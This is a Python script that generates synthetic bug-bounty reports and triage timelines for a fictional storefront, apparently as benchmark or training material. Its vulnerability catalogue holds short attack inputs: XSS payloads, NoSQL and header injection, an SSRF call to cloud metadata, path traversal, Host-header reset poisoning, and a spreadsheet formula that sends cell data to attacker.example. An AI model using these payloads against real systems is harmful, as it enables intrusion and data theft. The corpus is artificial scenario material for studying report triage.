#!/usr/bin/env python3
"""
One-off authoring tool (2026-12-08): grows the corpus from BRM-126 to ~BRM-400.

Deterministic. No model calls, no randomness: every choice comes from a hash of the scenario id. Run once, review,
commit the output. Re-running rewrites only BRM-126 and later (scenario files and index rows), never BRM-001..125.

    python3 tools/grow-corpus.py            # writes corpus/scenarios/BRM-126.yml … and appends to corpus/index.yml

Reporters are ROLES where a role exists (pro, beginner, dup-filer, slop2: see config/personas.yml and
docs/operating.md), so the accounts behind them can change later without touching the corpus.
"""
import hashlib, json, os, re, sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
FIRST = 126
BOUNTY = {'critical': 3000, 'high': 1500, 'medium': 500, 'low': 150, 'none': 0}
RANK = ['none', 'low', 'medium', 'high', 'critical']

def h(*parts):
    return int(hashlib.sha256('|'.join(map(str, parts)).encode()).hexdigest(), 16)

def pick(seq, *seed):
    return seq[h(*seed) % len(seq)]

# --------------------------------------------------------------------------------------------------------------------
# Catalogue. Each valid instance is a distinct root cause on Bramble Market (the storefront, its REST API, its source).
# (slug, title, asset, cwe, severity, request, observed, impact, fix)
# --------------------------------------------------------------------------------------------------------------------
V = [
  # --- access control / IDOR
  ('idor-addresses', 'Any user can read another customer\'s saved addresses', 'api', 'cwe-639', 'high',
   'GET {{base_url}}/api/Addresss/7\nAuthorization: Bearer <token for user 22>',
   'Returns the full name, street, city, zip and phone of address 7, which belongs to user 3.',
   'Every customer\'s home address and phone number can be enumerated by walking the id.',
   'Address reads now check the owner against the token. Thanks for the clean repro.'),
  ('idor-cards', 'Saved payment card details readable across accounts', 'api', 'cwe-639', 'high',
   'GET {{base_url}}/api/Cards/4\nAuthorization: Bearer <token for user 22>',
   'Returns cardholder name, card number (last 4 shown, full number in `cardNum`) and expiry of another user\'s card.',
   'Full card numbers and expiry dates of other customers are exposed.',
   'Card endpoints are scoped to the owner and the full number is no longer returned at all.'),
  ('idor-order-history', 'Order history of other users exposed via order id', 'api', 'cwe-639', 'medium',
   'GET {{base_url}}/rest/track-order/5267-f9cd5882f54c75a3\n(order id belonging to another account)',
   'Returns the other user\'s items, quantities, delivery address and total.',
   'Purchase history and delivery addresses of other customers can be read with an order id.',
   'Order tracking now requires the owner\'s session; the public tracking page shows status only.'),
  ('idor-recycles', 'Recycling requests of other users readable and editable', 'api', 'cwe-639', 'medium',
   'PUT {{base_url}}/api/Recycles/2\n{"quantity": 0, "isPickup": false}',
   'Request 2 (another user\'s pickup) is updated; GET shows the changed values.',
   'Customers can cancel or alter other customers\' recycling pickups and see their addresses.',
   'Recycles are owner-scoped for reads and writes now.'),
  ('idor-wallet', 'Wallet balance of any user readable by user id', 'api', 'cwe-639', 'medium',
   'GET {{base_url}}/rest/wallet/balance?UserId=3',
   'Returns `{"status":"success","data":42.5}` for user 3 while authenticated as user 22.',
   'Exposes other customers\' stored-value balances.',
   'The balance endpoint ignores the UserId parameter and uses the session user.'),
  ('idor-order-cancel', 'Orders of other customers can be cancelled', 'api', 'cwe-285', 'high',
   'PATCH {{base_url}}/rest/order/5267-f9cd5882f54c75a3/cancel\nAuthorization: Bearer <token for user 22>',
   'Another customer\'s pending order moves to `cancelled` and its stock is released.',
   'Any customer can cancel any pending order if they know or guess its id.',
   'Cancellation checks order ownership; order ids are also no longer guessable.'),
  ('bac-quantity', 'Stock quantities writable by any logged-in user', 'api', 'cwe-285', 'high',
   'PUT {{base_url}}/api/Quantitys/1\n{"quantity": 0}',
   'Product 1 shows as sold out for every customer.',
   'Any customer can mark any product sold out (or restock it), which breaks the storefront.',
   'Quantity writes are admin-only now.'),
  ('bac-admin-config', 'Application configuration readable without authentication', 'api', 'cwe-200', 'medium',
   'GET {{base_url}}/rest/admin/application-configuration',
   'Returns the full server config, including OAuth client ids, feature flags and the chatbot\'s training file path.',
   'Gives an attacker a map of internal configuration and integrations.',
   'The admin configuration endpoint requires an admin token now.'),
  ('bac-data-export-other', 'Data export can be pointed at another user\'s account', 'api', 'cwe-639', 'high',
   'POST {{base_url}}/rest/user/data-export\n{"UserId": 3, "format": "1"}',
   'The export contains user 3\'s orders, reviews and memories, not the caller\'s.',
   'GDPR export leaks another customer\'s personal data.',
   'Export ignores any user id in the body and exports the session user only.'),
  ('bac-mass-assignment-role', 'Role escalation to admin via mass assignment on profile update', 'api', 'cwe-915', 'critical',
   'PUT {{base_url}}/api/Users/22\n{"email":"me@bramble.example","role":"admin"}',
   'The response and the next login show `role: admin`; the admin pages load.',
   'Any customer can make themselves an administrator.',
   'User updates now allowlist fields; role is not writable through this endpoint.'),
  ('bac-deluxe-flag', 'Deluxe membership features unlocked by setting a flag in the basket request', 'api', 'cwe-639', 'medium',
   'POST {{base_url}}/rest/basket/6/checkout\n{"couponData":"","deluxe":true}',
   'Free express delivery and deluxe-only items are applied to a non-deluxe account.',
   'Paid membership benefits can be obtained for free.',
   'Deluxe status is read from the account, not the request.'),
  # --- business logic
  ('bl-negative-quantity', 'Negative basket quantity reduces the order total below zero', 'api', 'cwe-840', 'high',
   'PUT {{base_url}}/api/BasketItems/12\n{"quantity": -50}',
   'Checkout total becomes negative and the difference is credited to the wallet.',
   'Customers can mint wallet credit and buy items for free.',
   'Quantities are validated server-side (1–5) on every write.'),
  ('bl-coupon-race', 'Single-use coupon can be redeemed many times with parallel requests', 'api', 'cwe-362', 'medium',
   '20 parallel requests:\nPUT {{base_url}}/rest/basket/6/coupon/WMNSDY2026',
   '14 of 20 succeed; the discount is applied to 14 separate orders.',
   'One-time promotional codes can be reused, costing the business money.',
   'Coupon redemption is now an atomic conditional update.'),
  ('bl-wallet-topup', 'Wallet top-up credits the requested amount, not the charged amount', 'api', 'cwe-840', 'critical',
   'PUT {{base_url}}/rest/wallet/balance\n{"balance": 1000, "paymentId": 3}\n(payment card charged 0.01)',
   'Wallet shows +1000 while the card statement shows a 0.01 charge.',
   'Unlimited store credit for a cent.',
   'Top-ups credit the amount actually captured by the payment provider.'),
  ('bl-shipping-free', 'Delivery method price taken from the client', 'api', 'cwe-602', 'medium',
   'PUT {{base_url}}/rest/basket/6/checkout\n{"deliveryMethodId":1,"deliveryPrice":0}',
   'Express delivery is applied with a price of 0.',
   'Paid delivery options can be had for free.',
   'Delivery prices are computed server-side from the method id.'),
  ('bl-review-rating-bypass', 'Product reviews accept ratings outside 1–5', 'api', 'cwe-20', 'low',
   'POST {{base_url}}/api/Feedbacks\n{"comment":"x","rating":-100}',
   'The product\'s average rating drops sharply from one review.',
   'A single account can sink any product\'s rating.',
   'Ratings are validated to 1–5 server-side.'),
  ('bl-gift-card-enum', 'Gift card codes are sequential and can be enumerated', 'api', 'cwe-330', 'high',
   'GET {{base_url}}/rest/giftcard/BRM-000123 … BRM-000999',
   'About 1 in 9 sequential codes returns a live balance.',
   'Unredeemed gift cards can be found and spent by anyone.',
   'Gift card codes are random 16-character values now; old cards were reissued.'),
  # --- authentication / session
  ('auth-rate-limit-login', 'No rate limiting on login enables credential spraying', 'api', 'cwe-307', 'medium',
   'POST {{base_url}}/rest/user/login  ×5,000 in 4 minutes, rotating 50 common passwords over 100 known emails',
   'No throttling, no lockout, no captcha. Two weak accounts were found during the test (test accounts only).',
   'Practical password spraying against every customer account.',
   'Login is rate-limited per IP and per account, with a captcha after repeated failures.'),
  ('auth-jwt-no-revoke', 'JWT stays valid after logout and password change', 'api', 'cwe-613', 'medium',
   'Log in, copy the token, log out, change the password, then:\nGET {{base_url}}/rest/user/whoami\nAuthorization: Bearer <old token>',
   'The old token still authenticates for its full 6-hour lifetime.',
   'A stolen token cannot be killed by the user.',
   'Tokens now carry a session version that logout and password change bump.'),
  ('auth-reset-token-reuse', 'Password reset tokens never expire and can be reused', 'web', 'cwe-640', 'medium',
   'Request a reset, use the link, then use the same link again 3 days later.',
   'The second use also succeeds and sets a new password.',
   'A leaked reset link is a permanent account takeover.',
   'Reset tokens are single-use and expire after 30 minutes.'),
  ('auth-host-header-reset', 'Password reset link built from the Host header', 'web', 'cwe-640', 'high',
   'POST {{base_url}}/rest/user/reset-password\nHost: attacker.example\n{"email":"victim@bramble.example"}',
   'The victim receives a reset link pointing at attacker.example with a valid token.',
   'One click by the victim hands the reset token to the attacker.',
   'Reset links are built from the configured base URL only.'),
  ('auth-email-change-no-reauth', 'Email address can be changed without the current password', 'web', 'cwe-620', 'medium',
   'PUT {{base_url}}/api/Users/22\n{"email":"attacker@example.test"}\n(session only, no password)',
   'Email changes immediately; a password reset can then be sent to the new address.',
   'A brief session hijack turns into a permanent takeover.',
   'Email changes require the current password and a confirmation to the old address.'),
  ('auth-2fa-replay', '2FA code can be replayed within its window', 'api', 'cwe-294', 'low',
   'Use the same TOTP code twice within 30 seconds on POST {{base_url}}/rest/2fa/verify',
   'Both requests succeed.',
   'An intercepted 2FA code can be reused once.',
   'Each TOTP code is accepted once.'),
  ('auth-2fa-bypass-tmp-token', '2FA step can be skipped by reusing the temporary login token', 'api', 'cwe-287', 'high',
   'POST {{base_url}}/rest/user/login → tmpToken\nGET {{base_url}}/rest/basket/6\nAuthorization: Bearer <tmpToken>',
   'The pre-2FA token is accepted on authenticated endpoints.',
   'Anyone with the password can bypass 2FA entirely.',
   'Temporary tokens are only accepted by the 2FA verify endpoint.'),
  ('auth-oauth-email-merge', 'OAuth sign-in merges into an existing account by unverified email', 'web', 'cwe-287', 'critical',
   'Sign in with an OAuth provider account whose (unverified) email is victim@bramble.example.',
   'The session lands in the victim\'s existing Bramble account.',
   'Full account takeover of any customer whose email is known.',
   'OAuth only links to existing accounts after the email is verified with the provider and confirmed by the user.'),
  ('auth-weak-password-policy', 'Password policy accepts single-character passwords', 'web', 'cwe-521', 'low',
   'Register with password `a`.',
   'Registration succeeds.',
   'Customers can pick trivially guessable passwords.',
   'Minimum length 10 and a breached-password check on registration and change.'),
  ('auth-session-fixation', 'Session token not rotated on login', 'web', 'cwe-384', 'medium',
   'Set the `token` cookie before login, log in, compare.',
   'The pre-login cookie value stays in use after login.',
   'An attacker who can plant a cookie can ride the victim\'s session.',
   'A fresh token is issued at every login.'),
  # --- injection / xss
  ('xss-review-author', 'Stored XSS via product review author field', 'api', 'cwe-79', 'high',
   'POST {{base_url}}/api/Products/1/reviews\n{"message":"ok","author":"<img src=x onerror=alert(document.domain)>"}',
   'Script runs for every visitor of product 1.',
   'Session theft from any shopper who opens the product.',
   'Review authors come from the session and all review fields are encoded on render.'),
  ('xss-track-order', 'Reflected XSS in the order tracking page', 'web', 'cwe-79', 'medium',
   '{{base_url}}/#/track-result?id=<iframe src="javascript:alert(document.domain)">',
   'The payload executes when the link is opened.',
   'A crafted link runs script in a victim\'s Bramble session.',
   'The id is encoded and validated against the order id format.'),
  ('xss-svg-avatar', 'Stored XSS through SVG profile image upload', 'web', 'cwe-79', 'medium',
   'Upload an SVG with an inline <script> as the profile image, then open the image URL.',
   'Script executes on the Bramble origin.',
   'A link to the avatar runs script in the victim\'s session.',
   'SVG uploads are rejected; images are served from a separate sandboxed domain.'),
  ('xss-order-email', 'HTML injection in order confirmation email via delivery name', 'api', 'cwe-80', 'medium',
   'Set the delivery name to `<a href="https://attacker.example">Your order was cancelled — click here</a>`',
   'The confirmation email renders the link as part of Bramble\'s message.',
   'Convincing phishing sent from Bramble\'s own mail domain.',
   'Email templates escape all user-provided fields.'),
  ('inj-csv-export', 'Formula injection in the CSV data export', 'api', 'cwe-1236', 'low',
   'Set the account name to `=HYPERLINK("https://attacker.example?x="&A1,"x")`, export, open in a spreadsheet.',
   'The cell is evaluated as a formula.',
   'Exported data can exfiltrate neighbouring cells when opened.',
   'Export prefixes formula-leading cells with a quote.'),
  ('inj-prototype-pollution', 'Prototype pollution in the basket merge endpoint', 'api', 'cwe-1321', 'high',
   'POST {{base_url}}/rest/basket/6/merge\n{"__proto__":{"isAdmin":true}}',
   'Subsequent requests from any user see `isAdmin: true` on new objects until restart.',
   'Process-wide privilege confusion; admin checks that read the flag pass.',
   'The merge now uses a safe deep-merge that ignores __proto__ and constructor.'),
  ('inj-nosql-tracking', 'NoSQL operator injection in order tracking', 'api', 'cwe-943', 'high',
   'GET {{base_url}}/rest/track-order/{"$ne":null}',
   'Returns every order in the collection.',
   'All orders, addresses and totals are readable.',
   'The order id is validated and cast to a string before the query.'),
  ('inj-ssrf-image-url', 'SSRF via product image URL import', 'api', 'cwe-918', 'high',
   'POST {{base_url}}/profile/image/url\n{"imageUrl":"http://169.254.169.254/latest/meta-data/"}',
   'The fetched metadata is stored as the profile image and can be read back.',
   'Reach into the internal network and cloud metadata.',
   'URL imports go through an egress proxy that blocks internal ranges.'),
  ('inj-path-traversal-ftp', 'Path traversal in the file download endpoint', 'web', 'cwe-22', 'high',
   'GET {{base_url}}/ftp/..%252f..%252fpackage.json%2500.md',
   'Returns the server\'s package.json from outside the served directory.',
   'Arbitrary file read on the application server.',
   'Paths are normalised and confined to the served directory before any extension check.'),
  ('inj-open-redirect-at', 'Open redirect via userinfo in the redirect allowlist check', 'web', 'cwe-601', 'low',
   '{{base_url}}/redirect?to=https://bramble.example@attacker.example',
   'The browser lands on attacker.example.',
   'Phishing links that start with Bramble\'s own domain.',
   'The redirect target is parsed and its host compared exactly.'),
  ('inj-email-header', 'Email header injection in the contact form', 'api', 'cwe-93', 'medium',
   'POST {{base_url}}/api/Feedbacks\n{"comment":"hi\\r\\nBcc: list@attacker.example","rating":5}',
   'The support notification is also delivered to the injected Bcc.',
   'Abuse of Bramble\'s mail server for spam.',
   'Header values are stripped of CR/LF.'),
  # --- information disclosure / config
  ('info-stack-trace', 'Search endpoint returns full stack traces with SQL', 'api', 'cwe-209', 'low',
   'GET {{base_url}}/rest/products/search?q=\'',
   'A 500 with the full SQL statement, file paths and library versions.',
   'Makes injection work and internal mapping much easier.',
   'Errors return a generic message; details go to logs only.'),
  ('info-cors-credentials', 'CORS reflects any Origin with credentials on user endpoints', 'api', 'cwe-942', 'medium',
   'GET {{base_url}}/rest/user/whoami\nOrigin: https://attacker.example\nCookie: token=…',
   '`Access-Control-Allow-Origin: https://attacker.example` and `Access-Control-Allow-Credentials: true`.',
   'Any website can read the logged-in user\'s profile.',
   'CORS is restricted to Bramble\'s own origins.'),
  ('info-token-in-url', 'Auth token passed in URL query for the chatbot widget', 'web', 'cwe-598', 'low',
   'Open the chatbot; the iframe URL contains `?token=<JWT>`.',
   'The token appears in server logs and Referer headers to the CDN.',
   'Session tokens leak to third parties.',
   'The widget authenticates with a postMessage handshake.'),
  ('info-memories-public', 'Photo wall exposes uploader email in image metadata', 'web', 'cwe-200', 'low',
   'Download any image from {{base_url}}/#/photo-wall and read its EXIF.',
   'The uploader\'s email address is in the Artist field.',
   'Customer emails are harvestable from public photos.',
   'Metadata is stripped on upload; existing images were cleaned.'),
  ('info-debug-endpoint', 'Debug metrics endpoint shows customer emails in labels', 'api', 'cwe-200', 'medium',
   'GET {{base_url}}/debug/vars',
   'Per-user counters labelled with email addresses.',
   'Customer email list exposed without authentication.',
   'The debug endpoint is off in production.'),
  ('info-backup-db', 'Database backup downloadable from a predictable path', 'web', 'cwe-530', 'critical',
   'GET {{base_url}}/backup/bramble-2026-11-30.sqlite',
   'A full SQLite copy of the production database, including password hashes.',
   'Complete customer data breach.',
   'Backups moved off the web root; the file was removed and credentials rotated.'),
  ('info-source-secret', 'Live payment provider secret committed in the source repository', 'source', 'cwe-798', 'high',
   '{{source_url}}/blob/main/config/production.yml, line 41: `payment_secret: sk_live_…`',
   'The key is accepted by the provider\'s API (checked with a read-only balance call).',
   'Refunds and payouts could be issued with Bramble\'s account.',
   'Key revoked, secret moved to the deployment environment, history purged.'),
  # --- source / supply chain
  ('src-ci-token', 'CI workflow prints a deploy token in public build logs', 'source', 'cwe-532', 'high',
   'Open the public CI log for any recent build of {{source_url}}; step "deploy" echoes `DEPLOY_TOKEN`.',
   'The token is visible in plain text.',
   'Anyone could deploy to Bramble\'s storefront.',
   'Token rotated, the echo removed, and log masking turned on.'),
  ('src-dependency-confusion', 'Internal package name unclaimed on the public registry', 'source', 'cwe-427', 'medium',
   '`@bramble/pricing-utils` is listed in package.json without a scope registry pin, and the name is unclaimed publicly.',
   'A build without the private registry config would install a public package of that name.',
   'Code execution in Bramble\'s build if anyone registers the name.',
   'Scope pinned to the private registry and the public name reserved.'),
  ('src-weak-jwt-secret', 'JWT signing secret is a dictionary word', 'source', 'cwe-321', 'critical',
   'The HS256 secret in {{source_url}} (lib/insecurity) cracks in seconds with a wordlist; forged tokens are accepted.',
   'A forged token for the admin account works against production.',
   'Forge a session for any user.',
   'Signing moved to RS256 with a key in the secret store; all sessions invalidated.'),
  # --- misc
  ('misc-unicode-email', 'Unicode-normalised email allows registering a lookalike of an existing account', 'web', 'cwe-176', 'medium',
   'Register `admın@bramble.example` (dotless ı). Password reset for `admin@…` then mails the new account.',
   'Reset emails for the real admin go to the lookalike mailbox in one flow.',
   'Account takeover via reset for some addresses.',
   'Emails are normalised (NFKC + casefold) before uniqueness checks and lookups.'),
  ('misc-captcha-reuse', 'Feedback captcha answer can be reused indefinitely', 'api', 'cwe-804', 'low',
   'Solve one captcha, then reuse the same captchaId and answer in 500 POSTs to /api/Feedbacks.',
   'All 500 succeed.',
   'Automated spam through the feedback form.',
   'Captchas are single-use and expire after 5 minutes.'),
  ('misc-upload-size', 'Complaint attachment size limit enforced only in the browser', 'api', 'cwe-770', 'low',
   'POST {{base_url}}/file-upload with a 300 MB file.',
   'Upload accepted and stored.',
   'Disk exhaustion with a few requests.',
   'Server-side 10 MB limit.'),
  ('misc-account-delete-noreauth', 'Account deletion without re-authentication', 'web', 'cwe-306', 'low',
   'DELETE {{base_url}}/api/Users/22 with only the session cookie.',
   'Account deleted immediately.',
   'A CSRF or brief session access destroys the account.',
   'Deletion requires the password and a confirmation email.'),
  ('misc-clickjacking-change-pw', 'Change-password page can be framed', 'web', 'cwe-1021', 'low',
   'Frame {{base_url}}/#/privacy-security/change-password in an attacker page and overlay the form.',
   'The page renders in the frame; with the current password autofilled the submit can be clickjacked.',
   'Password change through a clickjacking lure.',
   'frame-ancestors none on all authenticated pages.'),
  ('misc-user-enum-reset', 'User enumeration via different password-reset responses at scale', 'api', 'cwe-204', 'low',
   'POST {{base_url}}/rest/user/reset-password for 10,000 addresses; responses differ for registered ones.',
   '1,312 registered customer emails identified in 6 minutes.',
   'Builds a target list for phishing and spraying.',
   'Uniform responses and rate limiting on the reset endpoint.'),
]

# Informative: real observations, no security impact the team will pay for. (slug, title, asset, cwe, body, team reason)
INF = [
  ('csp-missing', 'Missing Content-Security-Policy header', 'web', 'cwe-693',
   'The main site does not send a Content-Security-Policy header.', 'A CSP is on our roadmap, but on its own a missing header is not a vulnerability. Closing as informative.'),
  ('hsts-missing', 'HSTS max-age too short on the storefront', 'web', 'cwe-523',
   '`Strict-Transport-Security: max-age=300` is far below the recommended one year.', 'Noted for hardening; without a downgrade path this is best practice. Informative.'),
  ('version-header', 'Server version disclosed in X-Powered-By', 'web', 'cwe-200',
   '`X-Powered-By: Express` is present on every response.', 'Framework banners are not a vulnerability by themselves. Informative.'),
  ('clickjack-static', 'About page can be framed', 'web', 'cwe-1021',
   'The About Us page has no X-Frame-Options or frame-ancestors.', 'There are no state-changing actions on that page. Informative.'),
  ('logout-csrf', 'Logout endpoint vulnerable to CSRF', 'web', 'cwe-352',
   'A cross-site GET to the logout route signs the user out.', 'Logout CSRF is listed as informative in our policy.'),
  ('autocomplete-pw', 'Password field allows browser autocomplete', 'web', 'cwe-522',
   'The login form does not set autocomplete=off on the password field.', 'Password managers are a good thing. Informative.'),
  ('security-txt', 'security.txt reveals the security contact', 'web', 'cwe-200',
   '/.well-known/security.txt lists the security team\'s contact.', 'That file is public on purpose. Informative.'),
  ('robots-paths', 'robots.txt reveals the /ftp directory', 'web', 'cwe-200',
   'robots.txt disallows /ftp, which hints at a hidden directory.', 'robots.txt is not access control and /ftp is public by design. Informative.'),
  ('jquery-version', 'Outdated jQuery version in the legacy checkout page', 'web', 'cwe-1104',
   'The legacy checkout bundle includes jQuery 3.4.1, which has public advisories.', 'No exploitable sink was shown; we track the upgrade internally. Informative.'),
  ('source-maps', 'Production JavaScript source maps are public', 'web', 'cwe-540',
   'main.js.map is downloadable and reveals the original source.', 'Our source is public anyway. Informative.'),
  ('options-method', 'HTTP OPTIONS method enabled', 'api', 'cwe-749',
   'The API answers OPTIONS with an Allow header.', 'That is how CORS preflight works. Informative.'),
  ('rate-limit-newsletter', 'No rate limiting on newsletter signup', 'api', 'cwe-770',
   'Newsletter signups can be submitted rapidly without throttling.', 'There is no security impact shown beyond noise. Informative.'),
  ('cookie-samesite', 'Language preference cookie lacks SameSite', 'web', 'cwe-1275',
   'The `language` cookie has no SameSite attribute.', 'It holds a display preference, nothing sensitive. Informative.'),
  ('tls-cipher', 'TLS configuration grades B on a scanner', 'web', 'cwe-326',
   'A TLS scanner grades the storefront B because TLS 1.0 ciphers are offered.', 'Handled by our CDN; no practical attack shown. Informative.'),
  ('content-spoof-404', 'Text injection in the 404 page', 'web', 'cwe-74',
   'The 404 page echoes the requested path as text.', 'Plain-text reflection without markup is not exploitable. Informative.'),
  ('email-enum-register', 'Registration reveals whether an email is already used', 'api', 'cwe-204',
   'Registering an existing email returns "Email must be unique".', 'Registration enumeration is accepted risk; we rate-limit it. Informative.'),
  ('totp-window', '2FA accepts codes from the previous 30-second window', 'api', 'cwe-1390',
   'A code that just expired is still accepted for about 30 seconds.', 'That clock-skew tolerance is intentional. Informative.'),
  ('csv-injection-own', 'Formula injection in your own exported data', 'api', 'cwe-1236',
   'Putting =1+1 in my own name makes my export open with a formula.', 'Only the user\'s own data is affected. Informative.'),
  ('missing-referrer-policy', 'Missing Referrer-Policy header', 'web', 'cwe-200',
   'No Referrer-Policy header is sent.', 'Browsers default to strict-origin-when-cross-origin. Informative.'),
  ('open-redirect-internal', 'Redirect endpoint allows redirects within bramble.example', 'web', 'cwe-601',
   '/redirect?to=/#/basket redirects inside the site.', 'Same-site redirects are intended. Informative.'),
]

# Not applicable: out of scope or no vulnerability. (slug, title, asset, cwe, body, team reason)
NA = [
  ('na-dos-load', 'Storefront slows down under 10,000 requests per second', 'web', 'cwe-400',
   'I ran a load test with 10,000 requests per second and pages took 12 seconds to load.', 'Denial of service and load testing are out of scope. Please don\'t load-test production.'),
  ('na-leaked-creds', 'Customer password found in a third-party breach works on Bramble', 'web', 'cwe-521',
   'A password from a public breach compilation logs into a Bramble account.', 'Credential reuse from third-party breaches is out of scope. We\'ve prompted the user to reset.'),
  ('na-spf', 'Missing DMARC record on the mail domain', 'web', 'cwe-290',
   'The mail domain has no DMARC policy, so spoofed mail may be delivered.', 'Email DNS configuration is out of scope per our policy.'),
  ('na-cdn', 'Permissive CORS on the third-party CDN host', 'web', 'cwe-942',
   'The CDN host serving images reflects Origin.', 'That host belongs to a third party and is out of scope.'),
  ('na-self-xss', 'XSS in the search box (self)', 'web', 'cwe-79',
   'Typing <script> into the search box runs it in my own browser.', 'Self-XSS without a delivery vector is out of scope.'),
  ('na-staging', 'Staging host exposes a login page', 'web', 'cwe-200',
   'A staging login page is reachable on a staging hostname.', 'Staging hosts are out of scope.'),
  ('na-nft', 'NFT wallet signature can be replayed', 'web', 'cwe-294',
   'The NFT wallet page accepts a replayed signature.', 'Web3, NFT and wallet features are out of scope.'),
  ('na-mitm-ca', 'App traffic readable with a user-installed CA', 'web', 'cwe-295',
   'With my own CA installed on my phone I can read Bramble\'s traffic.', 'Attacks that need a compromised device are out of scope.'),
  ('na-social', 'Support agent gave out order status over chat after social engineering', 'web', 'cwe-1021',
   'I convinced a support agent to tell me an order\'s status.', 'Social engineering of staff is out of scope.'),
  ('na-theoretical', 'Theoretical timing difference in password comparison', 'api', 'cwe-208',
   'The password comparison might not be constant time.', 'No measurable difference was shown; theoretical issues without a PoC are not applicable.'),
  ('na-rooted', 'Session token stored in localStorage readable on a rooted device', 'web', 'cwe-922',
   'On a rooted Android device I can read the token from browser storage.', 'Requires full device compromise. Not applicable.'),
  ('na-ratelimit-search', 'Search API can be called many times', 'api', 'cwe-770',
   'I made 1,000 search requests in a minute.', 'Calling a public search API is not a vulnerability. Not applicable.'),
]

SPAM = [
  ('spam-seo', 'Boost Bramble Market to page one on Google — limited offer',
   'Dear Webmaster,\n\nYour website has great potential but is NOT on page one!! We provide 10,000 DO-FOLLOW backlinks and guaranteed #1 rankings.\n\nReply for our price list. Discount this month only!'),
  ('spam-crypto', 'Exclusive presale — BrambleCoin 10x guaranteed',
   'Hello Bramble community!!\n\nGet in early on the BrambleCoin presale. Guaranteed 10x returns. Send any amount to the wallet in my profile and receive bonus tokens instantly.'),
  ('spam-gibberish', 'test test asdf',
   'asdf asdf test 123 please ignore lkjhlkjh'),
  ('spam-extortion', 'Pay me or I publish your vulnerabilities',
   'I have found many serious vulnerabilities in your website. Pay 2 BTC within 48 hours or I will publish everything. No details until payment.'),
  ('spam-pentest-sales', 'Professional penetration testing services for Bramble Market',
   'Hi team, we are a certified pentest company. We found that your site may have vulnerabilities. Book a full audit with us at a special rate. Contact us for a proposal.'),
  ('spam-job', 'Job application — security engineer',
   'Hello, I am applying for a security engineer position at your company. Please find my CV. I have 3 years of experience. Waiting for your positive reply.'),
  ('spam-bounty-beg', 'Bounty for finding your website',
   'Hi, I found your website and it looks good. Do you give bounty for security research? Please send bounty to my PayPal. Thank you.'),
]

# --------------------------------------------------------------------------------------------------------------------
# Voices. Each returns (title, body, impact, claimed_severity).
# --------------------------------------------------------------------------------------------------------------------
def up(sev, n=1):
    return RANK[min(4, RANK.index(sev) + n)]

def voice_pro(sid, v, sev):
    slug, title, asset, cwe, _, req, obs, imp, _ = v
    cv = {'critical': '9.8', 'high': '8.1', 'medium': '6.5', 'low': '3.7'}[sev]
    body = (f"## TL;DR\n{title}.\n\n## Request\n```\n{req}\n```\n\n## Result\n{obs}\n\n"
            f"## Root cause\n{pick(['Server trusts a client-controlled value here.', 'Authorisation is checked on the route, not on the object.', 'Input reaches the sink without validation.', 'The check exists in the UI only.'], sid, 'rc')}\n\n"
            f"## Severity\nCVSS 3.1 ~{cv} ({sev}). Tested against my own test accounts only.")
    return title, body, imp, sev

def voice_nightjar(sid, v, sev):
    slug, title, asset, cwe, _, req, obs, imp, _ = v
    body = f"{title}.\n\n```\n{req}\n```\n\n{obs}\n\nSeverity: {sev}. Repro'd twice on fresh accounts."
    return title, body, imp, sev

def voice_quill(sid, v, sev):
    slug, title, asset, cwe, _, req, obs, imp, _ = v
    claimed = up(sev) if h(sid, 'qup') % 3 == 0 else sev
    body = (f"Hi Bramble team!\n\nWhile poking around this week I noticed something that I think you'll want to see. {title}.\n\n"
            f"## What I did\n```\n{req}\n```\n\n## What happened\n{obs} (I took screenshots of each step: the request in my proxy, the response, and the page afterwards.)\n\n"
            f"## Why it matters\n{imp}\n\nHappy to help retest. Thanks for running the program!")
    return title, body, imp, claimed

def voice_beginner(sid, v, sev, early):
    slug, title, asset, cwe, _, req, obs, imp, _ = v
    if early:
        body = (f"Hi, I am new to bug bounty so sorry if this is wrong.\n\nI think I found a bug: {title.lower()}.\n\n"
                f"I did this:\n{req}\n\nand {obs[0].lower() + obs[1:]}\n\nI think this is high severity because it is a security problem. Please let me know if you need more.")
        claimed = 'high' if sev != 'critical' else 'critical'
    else:
        body = (f"## Summary\n{title}.\n\n## Steps to reproduce\n```\n{req}\n```\n\n## Observed\n{obs}\n\n## Impact\n{imp}\n\n"
                f"Tested with two accounts I own. Let me know if anything is unclear.")
        claimed = sev if h(sid, 'bup') % 2 else up(sev)
    return title, body, imp, claimed

def voice_dup(sid, v, sev):
    slug, title, asset, cwe, _, req, obs, imp, _ = v
    claimed = up(sev) if h(sid, 'dup') % 2 == 0 else sev
    body = (f"Hello Bramble security,\n\n{title}.\n\n**Request**\n```\n{req}\n```\n\n**Result**\n{obs}\n\n"
            f"**Impact**\n{imp}\n\nI checked hacktivity and didn't see this one disclosed, so hopefully it's new.")
    return title, body, imp, claimed

def slop_title(t, sid):
    return pick([f"CRITICAL: {t}!!!", f"CRITICAL VULNERABILITY - {t.upper()}", f"Critical Security Issue: {t}", f"[P1] {t} - URGENT"], sid, 'st')

def voice_slop(sid, title, req, obs, imp, second=False):
    if second:
        body = (f"🚨 Security Alert 🚨\n\nI have identified a serious vulnerability in Bramble Market.\n\n"
                f"**Vulnerability:** {title}\n**Severity:** P1 / Critical\n\n**Proof:**\n{req}\n\n{obs}\n\n"
                f"**Recommendation:**\n1. Patch immediately\n2. Conduct a full security audit\n3. Implement defense in depth\n\n"
                f"Kindly let me know the bounty amount for this finding. Regards.")
    else:
        body = (f"Dear Bramble Market Security Team,\n\nI am writing to report a **CRITICAL** vulnerability in your application.\n\n"
                f"## Summary\n{title}.\n\n## Steps to Reproduce\n{req}\n\n## Observed Result\n{obs}\n\n"
                f"## Remediation\n- Validate all input\n- Implement proper access control\n- Use a WAF\n- Follow OWASP Top 10\n\n"
                f"Please let me know about the bounty. Thank you.")
    return slop_title(title, sid), body, imp, 'critical'

# --------------------------------------------------------------------------------------------------------------------
# Timelines
# --------------------------------------------------------------------------------------------------------------------
ACK = ['Thanks — looking into this now.', 'Thanks for the report, we\'re reproducing it.', 'Got it, thanks. Checking on our side.',
       'Thanks for the clear write-up. Reproducing.', 'Received, thank you. We\'ll update you shortly.']

def d(sid, key, options):
    return pick(options, sid, key)

def tl_resolved(sid, sev, claimed, fix, note):
    t = [dict(after=d(sid, 'a1', ['45m', '2h', '5h', '1d', '2d']), by='team', do='comment', message=pick(ACK, sid, 'ack'))]
    t.append(dict(after=d(sid, 'a2', ['30m', '2h', '6h']), by='team', do='comment', internal=True, message=note))
    t.append(dict(after=d(sid, 'a3', ['20m', '1h', '4h']), by='team', do='state', state='triaged',
